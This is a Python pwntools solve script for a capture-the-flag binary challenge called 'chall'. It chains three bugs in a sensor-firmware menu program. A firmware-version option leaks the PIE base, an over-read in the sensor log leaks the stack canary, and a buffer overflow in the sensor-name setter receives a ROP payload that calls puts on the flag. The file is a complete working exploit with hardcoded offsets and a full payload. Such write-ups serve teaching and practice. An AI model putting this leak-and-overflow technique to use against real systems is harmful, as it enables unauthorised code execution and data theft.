#!/usr/bin/env python3
from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py              run against ./chall
# python3 solve.py HOST PORT    run against a remote copy

context.binary = exe = ELF("./chall", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    # setup() takes the flag from the FLAG variable first, so no /flag file is needed locally
    return exe.process(env={"FLAG": "local-test"})

# offsets (PIE)
OFF_MAIN     = 0x1793
OFF_POP_RDI  = 0x1229
OFF_RET      = 0x122e
OFF_FLAG     = 0x4060
OFF_PUTS_PLT = 0x1050

def main():
    p = conn()

    # ---- Stage 1: leak PIE base via firmware_version (option 6) ----
    p.sendlineafter(b'> ', b'6')
    p.recvuntil(b'Firmware base: ')
    main_leak = int(p.recvline().strip(), 16)
    base = main_leak - OFF_MAIN
    log.info(f'main   = {hex(main_leak)}')
    log.info(f'base   = {hex(base)}')
    assert base & 0xfff == 0, "PIE base not page aligned"

    # ---- Stage 2: leak stack canary via view_sensor_log (option 3) ----
    # write(1, buf, 0x50) with the canary 72 bytes after buf
    p.sendlineafter(b'> ', b'3')
    dump = p.recvn(0x50)
    canary = u64(dump[72:80])
    log.info(f'canary = {hex(canary)}')
    assert canary & 0xff == 0, "canary LSB not null"

    # ---- Stage 3: overflow in set_sensor_name (option 1) -> ROP puts(&flag) ----
    pop_rdi = base + OFF_POP_RDI
    ret     = base + OFF_RET
    flag    = base + OFF_FLAG
    puts    = base + OFF_PUTS_PLT

    payload  = b'A' * 72          # fill to canary
    payload += p64(canary)        # canary
    payload += p64(0xdeadbeef)    # saved rbp
    payload += p64(pop_rdi)       # ret addr -> pop rdi ; ret
    payload += p64(flag)          # rdi = &flag
    payload += p64(ret)           # stack align
    payload += p64(puts)          # puts(&flag)
    assert len(payload) <= 0x80, f"payload too long {hex(len(payload))}"

    p.sendlineafter(b'> ', b'1')
    p.recvuntil(b'Sensor name: ')
    p.send(payload)

    # ---- read the flag ----
    p.recvuntil(b'Sensor name updated: ')
    p.recvline()                  # echo of the name
    print(p.recvrepeat(1.5).decode(errors='replace'))
    p.close()

if __name__ == '__main__':
    main()
